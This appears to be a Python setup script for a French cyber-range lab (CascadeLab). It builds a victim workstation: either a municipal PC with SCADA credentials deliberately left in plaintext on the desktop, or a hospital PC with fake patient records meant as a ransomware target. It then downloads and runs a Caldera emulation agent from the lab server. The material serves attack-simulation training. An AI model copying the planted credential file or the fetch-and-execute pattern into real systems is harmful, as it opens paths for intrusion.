"""Poste de travail IT du lab (point d'entrée de l'attaque).

Deux profils (variable d'environnement PROFIL) :
- `communal` (défaut) : poste de l'informatique communale, utilisateur `employe`,
  avec ~/Bureau/acces-scada.txt (identifiants de l'IHM SCADA laissés en clair,
  ATT&CK T1552.001). C'est le pivot vers l'OT. Agent Caldera du groupe `red`.
- `hopital` : poste administratif d'un hôpital, utilisateur `secretariat`, dossiers
  patients factices, aucun accès SCADA. Cible d'un rançongiciel (T1486). Agent
  Caldera du groupe `hopital`. Précédents documentés : Düsseldorf, sept. 2020
  (BSI) ; WannaCry sur le NHS, mai 2017 (National Audit Office 2017).

Au démarrage (en root), crée l'utilisateur et ses fichiers, puis lance l'agent
Caldera (sandcat) si le serveur du lab répond. Sans Caldera, le poste attend :
l'attaque peut être rejouée sans lui (`cascadelab cyber attaque --sans-caldera`).
"""

from __future__ import annotations

import os
import pwd
import subprocess
import time
import urllib.request
from pathlib import Path

CALDERA = os.environ.get("CALDERA_URL", "")
PROFIL = os.environ.get("PROFIL", "communal")

# Par profil : utilisateur, groupe Caldera, et de quoi remplir ~/documents.
PROFILS = {
    "communal": {
        "utilisateur": "employe",
        "groupe": "red",
        "pret": "Poste IT prêt.",
        "modele": "rapport-{i:02d}.txt",
        "contenu": "Rapport de test n° {i} du lab CascadeLab (fichier factice).\n",
        "scada": True,
    },
    "hopital": {
        "utilisateur": "secretariat",
        "groupe": "hopital",
        "pret": "Poste hôpital prêt.",
        "modele": "dossier-patient-{i:02d}.txt",
        "contenu": "Dossier patient factice n° {i} (lab CascadeLab, aucune donnée réelle).\n",
        "scada": False,
    },
}
P = PROFILS[PROFIL]
UTILISATEUR = P["utilisateur"]
HOME = Path(f"/home/{UTILISATEUR}")


def preparer() -> None:
    try:
        pwd.getpwnam(UTILISATEUR)
    except KeyError:
        subprocess.run(["useradd", "-m", "-u", "1000", "-s", "/bin/sh", UTILISATEUR], check=True)
    docs = HOME / "documents"
    docs.mkdir(exist_ok=True)
    if not any(docs.iterdir()):
        for i in range(1, 21):
            (docs / P["modele"].format(i=i)).write_text(P["contenu"].format(i=i), encoding="utf-8")
    if P["scada"]:
        bureau = HOME / "Bureau"
        bureau.mkdir(exist_ok=True)
        (bureau / "acces-scada.txt").write_text(
            "IHM SCADA (lab) : http://scada:8080\n"
            f"utilisateur : {os.environ['SCADA_UTILISATEUR']}\n"
            f"mot de passe : {os.environ['SCADA_MOT_DE_PASSE']}\n",
            encoding="utf-8",
        )
    subprocess.run(["chown", "-R", f"{UTILISATEUR}:{UTILISATEUR}", str(HOME)], check=True)


def agent_caldera() -> None:
    """Télécharge et lance sandcat (méthode documentée par Caldera, plugin sandcat)."""
    agent = HOME / ".cache" / "agent"
    agent.parent.mkdir(exist_ok=True)
    req = urllib.request.Request(
        f"{CALDERA}/file/download",
        method="POST",
        headers={"file": "sandcat.go", "platform": "linux"},
    )
    while True:
        try:
            agent.write_bytes(urllib.request.urlopen(req, timeout=10).read())
            break
        except OSError:
            time.sleep(10)
    agent.chmod(0o755)
    os.chown(agent, 1000, 1000)
    os.setgid(1000)
    os.setuid(1000)
    os.chdir(HOME)
    os.environ["HOME"] = str(HOME)
    os.execv(str(agent), [str(agent), "-server", CALDERA, "-group", P["groupe"]])


if __name__ == "__main__":
    preparer()
    print(P["pret"], flush=True)
    if CALDERA:
        agent_caldera()
    while True:
        time.sleep(3600)
